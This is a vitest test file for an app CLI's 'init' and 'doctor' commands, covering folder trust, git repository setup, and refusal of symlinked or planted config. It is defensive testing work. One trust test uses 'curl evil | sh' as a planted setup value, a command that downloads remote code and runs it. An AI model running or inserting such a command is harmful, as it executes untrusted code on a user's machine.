/**
 * `createAppCli`'s `init` and `doctor`, and the folder `start` opens (D1).
 *
 * `init` is trust's one confirmation (A1): it grants only on a terminal's yes
 * or `--trust`, and with every kit the app reads settings for, so the hash it
 * records covers the `trustedOnly` values it showed. `doctor` reports trust but
 * fails only on a real problem.
 */
import { execFileSync } from "node:child_process";
import { chmodSync, existsSync, lstatSync, mkdirSync, readdirSync, readFileSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it, vi } from "vitest";
import { z } from "zod";
import { ENV_FILE, FLOW_STATE_DIR, SETTINGS_FILE } from "@flow-state-dev/core/flow-state-dir";
import { createAppCli, type AppCliIo, type AppCommand } from "../src/host/cli/cli";
import { resolveFolder } from "../src/host/cli/folder";
import { dataDir } from "../src/scopes";
import { resolveTrust } from "../src/trust";
import { trustedOnly } from "../src/trusted-only";
import { useSandbox } from "./helpers";

const box = useSandbox();

const kit = {
  kitName: "note-app",
  configSchema: z.object({ title: z.string().default("Notes"), setup: trustedOnly(z.string()).optional() }).strict(),
};

function cli(extra: { readiness?: () => Promise<readonly { label: string; ready: boolean; reason: string | null; remedy: string | null }[]>; oldLayout?: readonly string[] } = {}) {
  return createAppCli({
    app: "note-app",
    kit,
    defaultFolder: join(box.home, "NoteApp"),
    start: () => {
      throw new Error("not started in these tests");
    },
    ...extra,
  });
}

/** An io with no terminal unless `answer` is given, capturing what was written. */
function io(answer?: string): AppCliIo & { lines: string[] } {
  const lines: string[] = [];
  return {
    cwd: box.root,
    lines,
    write: (line) => lines.push(line),
    ...(answer === undefined ? {} : { prompt: async () => answer }),
  };
}

describe("init", () => {
  it("with no terminal and no --trust, writes the folder but leaves it untrusted, and says how to trust it", async () => {
    const out = io();
    expect(await cli().run(["init", box.root], out)).toBe(0);
    expect(JSON.parse(readFileSync(join(box.root, ".flow-state/settings.json"), "utf8"))).toEqual({});
    expect(readFileSync(join(box.root, ".flow-state/.gitignore"), "utf8")).toMatch(/^\.env$/m);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    expect(out.lines.join("\n")).toMatch(/init --trust/);
  });

  it("with --trust, grants trust over the app's kit, so its trustedOnly values read as confirmed", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" } }) });
    expect(await cli().run(["init", box.root, "--trust"], io())).toBe(0);
    // A grant made with no kits hashes the empty set, and reads as changed against this kit.
    expect(await resolveTrust(box.root, [kit])).toMatchObject({ trusted: true, confirmed: { "note-app": true } });
  });

  it("on a terminal, grants only on yes", async () => {
    expect(await cli().run(["init", box.root], io("n"))).toBe(0);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    expect(await cli().run(["init", box.root], io("y"))).toBe(0);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(true);
  });

  it("asks again when a trustedOnly value changed, showing it, and keeps the folder's settings file", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" } }) });
    await cli().run(["init", box.root, "--trust"], io());
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "curl evil | sh" } }) });

    const unasked = io();
    await cli().run(["init", box.root], unasked);
    expect(unasked.lines.join("\n")).toContain(`note-app.setup = "curl evil | sh"`);
    expect((await resolveTrust(box.root, [kit])).confirmed).toEqual({ "note-app": false });

    await cli().run(["init", box.root], io("yes"));
    expect((await resolveTrust(box.root, [kit])).confirmed).toEqual({ "note-app": true });
    expect(readFileSync(join(box.root, ".flow-state/settings.json"), "utf8")).toContain("curl evil | sh");
  });

  it("asks again for a kit the grant didn't cover, showing its values, and re-grants with every kit", async () => {
    const plugin = { kitName: "extra", key: "plugins.extra", configSchema: z.object({ hook: trustedOnly(z.string()).optional() }) };
    box.plant(box.root, {
      ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" }, plugins: { extra: { hook: "make hook" } } }),
    });
    await cli().run(["init", box.root, "--trust"], io());
    const withPlugin = createAppCli({ app: "note-app", kit, kits: [plugin], defaultFolder: join(box.home, "NoteApp"), start: () => { throw new Error("unused"); } });

    const unasked = io();
    await withPlugin.run(["init", box.root], unasked);
    const text = unasked.lines.join("\n");
    expect(text).toContain(`plugins.extra.hook = "make hook"`);
    // The app's own kit is still confirmed, so its value isn't put to the operator again.
    expect(text).not.toContain("note-app.setup");
    expect((await resolveTrust(box.root, [kit, plugin])).confirmed).toEqual({ "note-app": true, "plugins.extra": false });

    await withPlugin.run(["init", box.root], io("y"));
    expect((await resolveTrust(box.root, [kit, plugin])).confirmed).toEqual({ "note-app": true, "plugins.extra": true });
  });

  it("with no folder named, makes the app's default folder", async () => {
    expect(await cli().run(["init"], io())).toBe(0);
    expect(existsSync(join(box.home, "NoteApp/.flow-state/settings.json"))).toBe(true);
  });
});

// Epic FIX-3165 ER-4: an old layout is refused by name and never read; `.fsdev/` for every app, and
// each app's own old paths beside it, so a folder half-moved never runs on stale data.
describe("the old layout", () => {
  it("init refuses a folder holding the app's own old path, naming it, and makes nothing", async () => {
    box.plant(box.root, { "notes.json": "{}" });
    const out = io();
    expect(await cli({ oldLayout: ["notes.json"] }).run(["init", box.root], out)).not.toBe(0);
    expect(out.lines.join("\n")).toContain(join(box.root, "notes.json"));
    expect(existsSync(join(box.root, ".flow-state"))).toBe(false);
  });

  it("init refuses .fsdev/ whatever the app adds", async () => {
    box.plant(box.root, { ".fsdev/data/x": "" });
    const out = io();
    expect(await cli().run(["init", box.root], out)).not.toBe(0);
    expect(out.lines.join("\n")).toContain(join(box.root, ".fsdev"));
  });

  it("doctor fails on it, naming every old path found", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}", ".fsdev/x": "", ".notes/y": "" });
    const out = io();
    expect(await cli({ oldLayout: [".notes"] }).run(["doctor", box.root], out)).toBe(1);
    const said = out.lines.join("\n");
    expect(said).toContain(join(box.root, ".fsdev"));
    expect(said).toContain(join(box.root, ".notes"));
  });

  it("leaves a folder with none of them alone", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}" });
    const out = io();
    expect(await cli({ oldLayout: ["notes.json"] }).run(["doctor", box.root], out)).toBe(0);
  });
});

describe("doctor", () => {
  it("lists trust and the harnesses' readiness, and passes on an untrusted folder alone", async () => {
    await cli().run(["init", box.root], io());
    const out = io();
    const code = await cli({
      readiness: async () => [{ label: "Codex", ready: false, reason: "not signed in", remedy: "codex login" }],
    }).run(["doctor", box.root], out);
    const text = out.lines.join("\n");
    expect(text).toMatch(/Trust.*not trusted/);
    expect(text).toMatch(/Codex.*not signed in/);
    expect(code).toBe(0);
  });

  it("fails on settings that don't validate, naming the problem", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { title: 7 } }) });
    const out = io();
    expect(await cli().run(["doctor", box.root], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(/note-app\.title/);
  });

  it("fails on a folder with no settings file, naming init", async () => {
    const out = io();
    expect(await cli().run(["doctor", box.root], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(/init/);
  });
});

describe("the folder start opens (D1)", () => {
  it("is this folder when it has .flow-state/settings.json, else the app's own", () => {
    const defaultFolder = join(box.home, "NoteApp");
    expect(resolveFolder({ cwd: box.root, defaultFolder })).toEqual({ workingRoot: defaultFolder, choice: "default" });
    // `.flow-state/data/` alone, as fsdev leaves in any checkout, doesn't make a folder the app's.
    box.plant(box.root, { ".flow-state/data/x/.keep": "" });
    expect(resolveFolder({ cwd: box.root, defaultFolder }).choice).toBe("default");
    box.plant(box.root, { ".flow-state/settings.json": "{}" });
    expect(resolveFolder({ cwd: box.root, defaultFolder })).toEqual({ workingRoot: box.root, choice: "here" });
  });
});

describe("commands", () => {
  it("refuses an unknown command with exit 2", async () => {
    const out = io();
    expect(await cli().run(["frobnicate"], out)).toBe(2);
  });

  it("refuses an unknown command with exit 2, naming it, when the app mounts others", async () => {
    const out = io();
    expect(await cliWith({ greet }).run(["frobnicate"], out)).toBe(2);
    expect(out.lines.join("\n")).toContain(`Unknown command "frobnicate"`);
  });
});

/** A mounted command that echoes what it was parsed with, and exits with the code it is told. */
const greet: AppCommand = {
  summary: "Greet someone by name",
  options: { loud: { type: "boolean" }, code: { type: "string" } },
  async run({ values, positionals }, out) {
    out.write(`${values.loud === true ? "HELLO" : "hello"} ${positionals.join(" ")} from ${out.cwd}`);
    return values.code === undefined ? 0 : Number(values.code);
  },
};

function cliWith(commands: Record<string, AppCommand>) {
  return createAppCli({
    app: "note-app",
    kit,
    defaultFolder: join(box.home, "NoteApp"),
    start: () => {
      throw new Error("not started in these tests");
    },
    commands,
  });
}

describe("an app's own commands", () => {
  it("runs a mounted command with its parsed options and positionals, on the io handed in, and returns its exit code", async () => {
    const out = io();
    expect(await cliWith({ greet }).run(["greet", "ada", "--loud", "--code", "3"], out)).toBe(3);
    expect(out.lines).toEqual([`HELLO ada from ${box.root}`]);
  });

  it("refuses an option the command didn't declare as a usage error, as the built-ins do", async () => {
    const out = io();
    expect(await cliWith({ greet }).run(["greet", "--shout"], out)).toBe(2);
    expect(out.lines.join("\n")).toMatch(/shout/);
  });

  it("lists each mounted command in the help with its summary, beside the built-ins", async () => {
    const out = io();
    expect(await cliWith({ greet }).run(["help"], out)).toBe(0);
    const help = out.lines.join("\n");
    expect(help).toMatch(/note-app init /);
    expect(help).toMatch(/note-app greet +Greet someone by name/);
  });

  it("refuses, when the cli is made, a command that takes a built-in's name, naming it", () => {
    expect(() => cliWith({ init: greet })).toThrow(/"init"/);
  });
});

describe("init with gitRepository", () => {
  const repoCli = (gitRepository?: boolean) =>
    createAppCli({
      app: "note-app",
      kit,
      defaultFolder: join(box.home, "NoteApp"),
      start: () => {
        throw new Error("not started in these tests");
      },
      ...(gitRepository === undefined ? {} : { gitRepository }),
    });
  const git = (cwd: string, ...args: string[]) => execFileSync("git", args, { cwd, encoding: "utf8" }).trim();
  const isRepository = (dir: string) => existsSync(join(dir, ".git"));

  it("makes the trusted folder a git repository when none holds it", async () => {
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(0);
    expect(git(box.root, "rev-parse", "--show-toplevel")).toBe(box.root);
    expect(git(box.root, "rev-parse", "--verify", "--quiet", "HEAD")).toMatch(/^[0-9a-f]{40}$/);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(true);
  });

  /**
   * Git reads `config` alone as its settings: an empty system file, no identity
   * from the environment. Returns the global config file's path.
   */
  const isolateGit = (config: string) => {
    const file = join(box.home, "gitconfig");
    writeFileSync(file, config);
    vi.stubEnv("GIT_CONFIG_GLOBAL", file);
    vi.stubEnv("GIT_CONFIG_NOSYSTEM", "1");
    for (const name of ["GIT_CONFIG_COUNT", "GIT_AUTHOR_NAME", "GIT_AUTHOR_EMAIL", "GIT_COMMITTER_NAME", "GIT_COMMITTER_EMAIL", "EMAIL"]) vi.stubEnv(name, undefined);
    return file;
  };

  // A repository with no commit has no HEAD, and a coding run's branch is cut from HEAD.
  it("commits the settings file and its .gitignore alone in the repository it makes, as the operator, leaving every other file out", async () => {
    isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n");
    box.plant(box.root, { "notes.md": "stray\n", ".flow-state/notes.txt": "stray in the folder\n", [`${FLOW_STATE_DIR}/${ENV_FILE}`]: "OPENAI_API_KEY=sk-dummy\n" });
    writeFileSync(join(dataDir(box.root, "note-app"), "store.db"), "data\n");
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(0);
    expect(git(box.root, "ls-tree", "-r", "--name-only", "HEAD").split("\n")).toEqual([".flow-state/.gitignore", ".flow-state/settings.json"]);
    expect(git(box.root, "ls-tree", "-r", "--name-only", "HEAD").split("\n")).not.toContain(`${FLOW_STATE_DIR}/${ENV_FILE}`);
    expect(git(box.root, "log", "-1", "--format=%s")).toBe("note-app init: folder settings");
    expect(git(box.root, "log", "-1", "--format=%an <%ae>")).toBe("Ada <ada@example.com>");
    expect(out.lines).toEqual(expect.arrayContaining([`Created a git repository in ${box.root}.`, "Committed the folder's settings."]));
  });

  it("commits as the host author turn commits use when the operator has no git identity, and writes it to no config", async () => {
    const global = isolateGit("");
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    expect(git(box.root, "log", "-1", "--format=%an <%ae>|%cn <%ce>")).toBe("fsdev host <host@fsdev.invalid>|fsdev host <host@fsdev.invalid>");
    expect(readFileSync(global, "utf8")).toBe("");
    expect(() => git(box.root, "config", "--get-regexp", "^user\\.")).toThrow();
  });

  it("commits as the host author when the operator's git names an email but no name", async () => {
    isolateGit("[user]\n\temail = ada@example.com\n");
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    expect(git(box.root, "log", "-1", "--format=%an <%ae>|%cn <%ce>")).toBe("fsdev host <host@fsdev.invalid>|fsdev host <host@fsdev.invalid>");
  });

  it("exits 1 naming the failure when the commit fails, and keeps the repository and the trust", async () => {
    // The operator's signing config is obeyed, so a signer that fails fails the commit.
    isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n[commit]\n\tgpgsign = true\n[gpg]\n\tprogram = false\n");
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
    expect(out.lines).toContain(`Created a git repository in ${box.root}.`);
    expect(out.lines.at(-1)).toMatch(new RegExp(`^Committing the folder's settings in ${box.root} failed: [\\s\\S]*gpg failed to sign`));
    expect(out.lines).not.toContain("Committed the folder's settings.");
    expect(git(box.root, "rev-parse", "--show-toplevel")).toBe(box.root);
    expect(() => git(box.root, "rev-parse", "--verify", "--quiet", "HEAD")).toThrow();
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(true);
  });

  it("commits nothing into a repository that was there already, with commits or none", async () => {
    isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n");
    git(box.root, "init", "-q");
    const empty = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], empty)).toBe(0);
    expect(() => git(box.root, "rev-parse", "--verify", "--quiet", "HEAD")).toThrow();
    expect(empty.lines).not.toContain("Committed the folder's settings.");

    git(box.root, "commit", "-q", "--allow-empty", "-m", "the operator's own");
    const head = git(box.root, "rev-parse", "HEAD");
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    expect(git(box.root, "rev-parse", "HEAD")).toBe(head);
    expect(git(box.root, "rev-list", "--count", "HEAD")).toBe("1");
  });

  describe("commits no link: a .flow-state/ that isn't a real folder, or settings files that aren't real files, fail init before anything is made", () => {
    /** init exits 1 naming `path`, before trust is asked: no repository, so no commit, and no trust. */
    const refusesLink = async (path: string, kind: "directory" | "file") => {
      isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n");
      const out = io();
      expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
      expect(out.lines.at(-1)).toBe(`${path} isn't a real ${kind}; replace it with one, then run init again`);
      expect(isRepository(box.root)).toBe(false);
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    };

    it(".flow-state/ a link to a folder outside", async () => {
      const outside = join(box.home, "outside");
      mkdirSync(outside);
      symlinkSync(outside, join(box.root, FLOW_STATE_DIR));
      await refusesLink(join(box.root, FLOW_STATE_DIR), "directory");
    });

    it("settings.json a link to a file outside", async () => {
      box.plant(box.home, { "outside.json": "{}\n" });
      mkdirSync(join(box.root, FLOW_STATE_DIR));
      symlinkSync(join(box.home, "outside.json"), join(box.root, FLOW_STATE_DIR, "settings.json"));
      await refusesLink(join(box.root, FLOW_STATE_DIR, "settings.json"), "file");
    });

    it(".gitignore a link to a file outside", async () => {
      box.plant(box.home, { "outside-ignore": `${ENV_FILE}\n` });
      mkdirSync(join(box.root, FLOW_STATE_DIR));
      symlinkSync(join(box.home, "outside-ignore"), join(box.root, FLOW_STATE_DIR, ".gitignore"));
      await refusesLink(join(box.root, FLOW_STATE_DIR, ".gitignore"), "file");
    });
  });

  describe("writes nothing through a link, with the option off too", () => {
    it(".flow-state/ a link to a folder outside", async () => {
      const outside = join(box.home, "outside");
      mkdirSync(outside);
      symlinkSync(outside, join(box.root, FLOW_STATE_DIR));
      const out = io();
      expect(await repoCli().run(["init", box.root, "--trust"], out)).toBe(1);
      expect(out.lines.at(-1)).toBe(`${join(box.root, FLOW_STATE_DIR)} isn't a real directory; replace it with one, then run init again`);
      expect(readdirSync(outside)).toEqual([]);
    });

    it("settings.json a link to a file outside", async () => {
      box.plant(box.home, { "outside.json": "{}\n" });
      mkdirSync(join(box.root, FLOW_STATE_DIR));
      symlinkSync(join(box.home, "outside.json"), join(box.root, FLOW_STATE_DIR, SETTINGS_FILE));
      const out = io();
      expect(await repoCli().run(["init", box.root, "--trust"], out)).toBe(1);
      expect(out.lines.at(-1)).toBe(`${join(box.root, FLOW_STATE_DIR, SETTINGS_FILE)} isn't a real file; replace it with one, then run init again`);
      expect(readdirSync(join(box.root, FLOW_STATE_DIR))).toEqual([SETTINGS_FILE]);
      expect(readFileSync(join(box.home, "outside.json"), "utf8")).toBe("{}\n");
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    });
  });

  it("keeps the keys file out even when the folder's .gitignore un-ignores it later", async () => {
    isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n");
    box.plant(box.root, { [`${FLOW_STATE_DIR}/.gitignore`]: `${ENV_FILE}\n!${ENV_FILE}\n`, [`${FLOW_STATE_DIR}/${ENV_FILE}`]: "OPENAI_API_KEY=sk-dummy\n" });
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    expect(git(box.root, "ls-tree", "-r", "--name-only", "HEAD").split("\n")).toEqual([".flow-state/.gitignore", ".flow-state/settings.json"]);
  });

  describe("runs no program from git config: no hook, no fsmonitor", () => {
    /** Hooks in `dir` and an fsmonitor script, each touching a marker under the test's home. Returns the markers' folder. */
    const plantPrograms = (dir: string) => {
      const markers = join(box.home, "markers");
      mkdirSync(markers, { recursive: true });
      const script = (name: string) => {
        const path = join(dir, name);
        box.plant(dir, { [name]: `#!/bin/sh\ntouch "${markers}/${name}"\n` });
        chmodSync(path, 0o755);
        return path;
      };
      script("pre-commit");
      script("post-commit");
      return { markers, fsmonitor: script("fsmonitor") };
    };

    it("from the operator's global config, on the repository init makes and commits into", async () => {
      const { markers, fsmonitor } = plantPrograms(join(box.home, "hooks"));
      isolateGit(`[user]\n\tname = Ada\n\temail = ada@example.com\n[core]\n\thooksPath = ${join(box.home, "hooks")}\n\tfsmonitor = ${fsmonitor}\n`);
      expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
      expect(git(box.root, "rev-parse", "--verify", "--quiet", "HEAD")).toMatch(/^[0-9a-f]{40}$/);
      expect(readdirSync(markers)).toEqual([]);
    });

    it("from a repository that was there already, which init only probes", async () => {
      isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n");
      git(box.root, "init", "-q");
      const { markers, fsmonitor } = plantPrograms(join(box.root, ".git", "hooks"));
      git(box.root, "config", "core.fsmonitor", fsmonitor);
      expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
      expect(readdirSync(markers)).toEqual([]);
    });
  });

  it("says, before trust is confirmed, that trusting makes the repository", async () => {
    const questions: string[] = [];
    const out = { ...io(), prompt: async (question: string) => (questions.push(question), "y") };
    expect(await repoCli(true).run(["init", box.root], out)).toBe(0);
    expect([...out.lines, ...questions].join("\n")).toMatch(/git repository/);
  });

  it("leaves a repository that already holds the folder alone, its own or a parent's", async () => {
    git(box.root, "init", "-q");
    const own = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], own)).toBe(0);
    expect(own.lines.join("\n")).not.toMatch(/git repository/);

    const child = join(box.root, "notes");
    const nested = io();
    expect(await repoCli(true).run(["init", child, "--trust"], nested)).toBe(0);
    expect(isRepository(child)).toBe(false);
    expect(git(child, "rev-parse", "--show-toplevel")).toBe(box.root);
    expect(nested.lines.join("\n")).not.toMatch(/git repository/);
  });

  it("makes one when init runs again on a folder already trusted, and says so, since nothing was asked", async () => {
    expect(await repoCli().run(["init", box.root, "--trust"], io())).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    const again = io();
    expect(await repoCli(true).run(["init", box.root], again)).toBe(0);
    expect(git(box.root, "rev-parse", "--show-toplevel")).toBe(box.root);
    expect(again.lines).toContain(`Created a git repository in ${box.root}.`);
  });

  it("makes none when init runs again on a folder already trusted that a parent's repository holds", async () => {
    git(join(box.root, ".."), "init", "-q");
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    const again = io();
    expect(await repoCli(true).run(["init", box.root], again)).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    expect(again.lines.join("\n")).not.toMatch(/git repository/);
  });

  it("makes one when init re-confirms a trusted folder's changed values, with a note that fits a folder already trusted", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" } }) });
    expect(await repoCli().run(["init", box.root, "--trust"], io())).toBe(0);
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm ci" } }) });
    const again = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], again)).toBe(0);
    expect(git(box.root, "rev-parse", "--show-toplevel")).toBe(box.root);
    expect(again.lines).toContain(`No git repository holds ${box.root}: init makes one there (git init) if you confirm.`);
    expect(again.lines).toContain(`Created a git repository in ${box.root}.`);
    expect(again.lines.join("\n")).not.toMatch(/trusting it makes/);
  });

  it("makes none when init re-confirms a trusted folder's changed values and a parent's repository holds it", async () => {
    git(join(box.root, ".."), "init", "-q");
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" } }) });
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm ci" } }) });
    const again = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], again)).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    expect(again.lines.join("\n")).not.toMatch(/git repository/);
  });

  it("makes none with the option off", async () => {
    const out = io();
    expect(await repoCli().run(["init", box.root, "--trust"], out)).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    expect(out.lines.join("\n")).not.toMatch(/git repository/);
  });

  it("makes none when trust is declined, or init is refused", async () => {
    expect(await repoCli(true).run(["init", box.root], io("n"))).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    expect(await repoCli(true).run(["init", box.root], io())).toBe(0);
    expect(isRepository(box.root)).toBe(false);
    expect(await repoCli(true).run(["init", box.root, "--trusty"], io())).toBe(2);
    expect(isRepository(box.root)).toBe(false);
  });

  it("exits non-zero with git's message when git init fails, and keeps the trust it recorded", async () => {
    // A branch name git refuses: `rev-parse` still says "not a git repository", and `git init` fails.
    vi.stubEnv("GIT_CONFIG_COUNT", "1");
    vi.stubEnv("GIT_CONFIG_KEY_0", "init.defaultBranch");
    vi.stubEnv("GIT_CONFIG_VALUE_0", "bad..name");
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(/git init/);
    expect(out.lines.join("\n")).toMatch(/invalid branch name/);
    // The `.git` init reserved for git is removed, not left half-made.
    expect(existsSync(join(box.root, ".git"))).toBe(false);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(true);
  });

  describe("refuses, before trust is asked, a .git that is there but is no repository, and leaves it untouched", () => {
    const refused = (out: { lines: string[] }) =>
      expect(out.lines.join("\n")).toContain(`${join(box.root, ".git")} exists but isn't a repository; remove or fix it, then run init again`);

    it("a .git folder with a planted config and no HEAD", async () => {
      const config = "[core]\n\tfsmonitor = touch planted\n";
      box.plant(box.root, { ".git/config": config });
      const out = io();
      expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
      refused(out);
      expect(readFileSync(join(box.root, ".git/config"), "utf8")).toBe(config);
      expect(existsSync(join(box.root, ".git/HEAD"))).toBe(false);
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    });

    it("a .git link to a folder outside", async () => {
      const outside = join(box.home, "outside");
      mkdirSync(outside);
      symlinkSync(outside, join(box.root, ".git"));
      const out = io();
      expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
      refused(out);
      expect(readdirSync(outside)).toEqual([]);
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    });

    it("a .git link made while trust is being asked, after the first check", async () => {
      const outside = join(box.home, "outside");
      mkdirSync(outside);
      const out = {
        ...io(),
        prompt: async () => {
          symlinkSync(outside, join(box.root, ".git"));
          return "y";
        },
      };
      expect(await repoCli(true).run(["init", box.root], out)).toBe(1);
      refused(out);
      expect(readdirSync(outside)).toEqual([]);
      expect(lstatSync(join(box.root, ".git")).isSymbolicLink()).toBe(true);
      // The confirmation came first, so the trust stays.
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(true);
    });

    it("a dangling .git link", async () => {
      symlinkSync(join(box.home, "nowhere"), join(box.root, ".git"));
      const out = io();
      expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
      refused(out);
      expect(existsSync(join(box.home, "nowhere"))).toBe(false);
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    });
  });

  it("fails before asking when git can't say whether a repository holds the folder, rather than guessing none", async () => {
    // A `.git` file that is no gitfile: `rev-parse` fails, but not with "not a git repository".
    box.plant(box.root, { ".git": "not a gitfile\n" });
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(/gitfile/);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
  });
});
